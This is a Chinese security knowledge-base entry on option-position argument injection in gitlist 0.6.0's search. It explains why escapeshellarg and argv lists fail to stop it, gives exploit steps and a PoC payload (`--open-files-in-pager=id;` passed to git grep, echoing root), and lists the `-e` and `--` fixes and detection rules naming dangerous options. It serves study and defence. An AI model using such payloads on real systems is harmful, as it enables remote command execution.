---
id: web-generic-command-injection-option-position-argument-injection-git-pager
title: escapeshellarg / argv 列表挡不住的选项位参数注入：用户输入拼在选项位置时 --open-files-in-pager=id; 被 git grep 当作选项执行命令（gitlist 0.6.0 搜索 RCE）
type: scenario
domain: web
path: web/generic
technique: option-position-argument-injection-escapeshellarg-bypass
tags:
- web
- command-injection
- argument-injection
- escapeshellarg
- git
- option-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: gitlist 0.6.0（原文明确）
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:48:02+08:00'
  notes: 已对照原文（含4张截图）核对：gitlist 0.6.0 搜索处 escapeshellarg 后拼在选项位置，--open-files-in-pager=id; 回显 root；-e 修复与 cat --name 对比、Python subprocess 列表同样中招均与原文一致；删去原文未提及的 0.6.1 版本标注；affected_versions 原文明确为 gitlist 0.6.0。未实机复现 git 版本差异。
url: /docs/web/generic/web-generic-command-injection-option-position-argument-injection-git-pager/
draft: false
kb_aliases:
- 参数注入 选项位置
- escapeshellarg 绕过 参数注入
- git grep 参数注入
- --open-files-in-pager
- option injection 参数注入
- gitlist 0.6.0 RCE
---

## 一句话结论

`escapeshellarg()`（以及 Python `subprocess` 的参数列表）只保证用户输入是 shell 层的「一个参数值」，挡不住这个值被下游程序当成「选项」：当开发者把用户输入拼在命令行的选项位置（如 gitlist 0.6.0 的 `git grep -i --line-number {$query} $branch`）而不是选项值/pattern 位置时，输入 `--open-files-in-pager=id;` 会被 git 解析为 `--open-files-in-pager` 选项并执行其值里的命令（`id`）→ RCE。修复要针对选项解析：把用户输入用 `-e <pattern>` 固定在 pattern 值位置，或用 `--` 结束选项解析（gitlist 的修复是 `preg_replace` 去掉 `--?xxx` 前缀后拼到 `--` 后）。

## 原理

- **escapeshellarg 的边界**：`escapeshellarg()` 把输入用单引号包裹并转义内部单引号（`'` → `'\''`），防的是「用户输入逃出参数值位置」、变成多个参数或注入 shell 元字符（分号、反引号等，那是 `escapeshellcmd` 的职责）。但它不改变「这个参数以 `-` 开头时会被程序当选项」这一事实。
- **选项位**：命令行的 getopt 风格解析器把任意以 `-` 开头的 token 当选项。`git grep -i --line-number '--open-files-in-pager=id;' master` 中的字符串虽然被单引号包着，却处在「选项位置」，git 直接把 `--open-files-in-pager=id;` 当选项（其值就是一条要执行的命令）→ 原文实测回显 `uid=0(root) gid=0(root) groups=0(root)`。
- **单引号不区分「值」与「选项」**：`cat '--name'` 依然被 cat 报 `unrecognized option '--name'`，只有 `cat -- --name` 才会读文件——`--` 才表示「之后不再有选项」。
- **不是 PHP 专利**：Python `subprocess.run(['git','grep','-i','--line-number', query, 'master'])` 的参数列表等价于 escapeshellarg 的防护，把 `query` 设为 `--open-files-in-pager=id;` 同样中招（原文实测同样回显 uid=0(root)）。
- **正确修复**：
  - 用 `-e <pattern>` 把用户输入放到 pattern 的值位置：`git grep -i --line-number -e '--open-files-in-pager=id;' master` → 仅当作待搜索字符串（原文图 02）；grep man page 明确要求以 `-` 开头的 pattern 用 `-e`。
  - 或 `--` 结束选项：`git grep -i --line-number -- {$query} $branch`，并配合 `preg_replace('/(--?[A-Za-z0-9\-]+)/', '', $query)` 去掉 `-` 开头的片段（gitlist 开发者的修复方案，原文未注明版本；会略影响正常搜索）。
  - 通用原则：凡是拼接外部命令，让用户输入始终处于「选项值位置」（`-e <input>` / `--flag=<input>`）或用 `--` 隔断；`escapeshellarg` 只是必要不充分。

## 触发条件

- 应用拼接命令行调用外部程序（PHP `shell_exec`/`system`/`proc_open`、Python `subprocess` 列表等均可）；
- 用户可控输入被放在参数的「选项位置」：既没有 `-e`/`--` 隔离，也没有拒绝/剥离 `-` 开头输入；
- 该外部程序存在能造成命令执行/文件写读的选项（如 git grep 的 `--open-files-in-pager`、git 的 `--exec`/`--upload-pack`）。

## 利用步骤

1. 定位把用户输入拼进命令（或 argv 数组）的点，确认输入落在选项位置；
2. 查目标程序有没有「值会被执行」的选项：`git grep` 的 `--open-files-in-pager=<cmd>`；
3. 提交 `--open-files-in-pager=id;`（可在末尾加 `;` 让后续 token 被忽略）；
4. 命令变为 `git grep -i --line-number '--open-files-in-pager=id;' master`，git 执行 `id` → 回显 uid；
5. 无回显时用写文件/带外变体。

## PoC

gitlist 0.6.0 漏洞代码（`$query` 经 escapeshellarg 后拼在选项位置）：

```php
$query = escapeshellarg($query);
$results = $this->getClient()->run($this, "grep -i --line-number {$query} $branch");
```

原文命令行复现：

```text
$ git grep -i --line-number '--open-files-in-pager=id;' master
uid=0(root) gid=0(root) groups=0(root)
```

Python subprocess 参数列表（同样中招）：

```python
import subprocess
query = '--open-files-in-pager=id;'
subprocess.run(['git', 'grep', '-i', '--line-number', query, 'master'], cwd='/tmp/vulhub')
# → uid=0(root) gid=0(root) groups=0(root)
```

修复对照（`-e` 把输入固定在 pattern 值位置，只当字符串）：

```text
$ git grep -i --line-number -e '--open-files-in-pager=id;' master
（无 id 输出）
```

## 变体与关联

- [[web-php-rce-cve-2012-1823-php-cgi-querystring-argument-injection]]：同一原理的 php-cgi 实例（query string 被当 `-d` 选项）。
- [[web-php-rce-mail-additional-parameters-sendmail-x-log-webshell]]、[[web-php-rce-phpmailer-cve-2016-10045-single-quote-escapeshellarg-escapeshellcmd-sendmail-x-log]]：mail() 第五参数注入 sendmail `-X` 写日志 getshell。
- [[pentest-initial-access-electron-protocol-gpu-launcher-switch-command-exec]]：Electron `--gpu-launcher=cmd.exe /c start calc` 选项注入。
- [[web-php-rce-elfinder-cve-2021-32682-archive-name-zip-tt-command]]：escapeshellarg 之后名字仍被 zip 当选项（`-T`/`-TT`）。
- [[cloud-container-docker-build-cve-2019-13139-git-url-fragment-upload-pack-argument-injection]]：git `--upload-pack` 选项注入。
- [[web-generic-command-injection-api-shell-semantics]]：先判定命令执行 API 是否经过 shell；[[web-generic-command-injection-find-exec-argument-injection]]、[[web-generic-command-injection-wget-argument-injection-newline-body-file-exfil]]、[[web-generic-pandoc-format-arg-injection-include-after-body-file-read]]、[[web-generic-command-injection-curl-url-option-injection-f-upload-file]]：其它程序的选项注入。
- 边界：输入被固定在选项值位置（`-e`/`--flag=`）或用 `--` 隔断后失效；不同 git 版本的 `--open-files-in-pager` 行为可能有差异；Windows 下 git 参数解析差异需实测。

## 检测与防御

- 防御：用 `-e <pattern>` 或 `--` 把用户输入固定为值/终止选项解析；拒绝或剥离 `-` 开头的输入；改用 argv 数组只是必要不充分（仍要防选项注入）；审查被调程序的危险选项（`--exec`、`--upload-pack`、`--open-files-in-pager`、`-X`、`-d` 等）。
- 检测：请求参数值以 `--`、`-` 开头且命中危险选项名（`--open-files-in-pager`、`--exec`、`--upload-pack`、`-X`、`-d`）的告警；升级 gitlist。
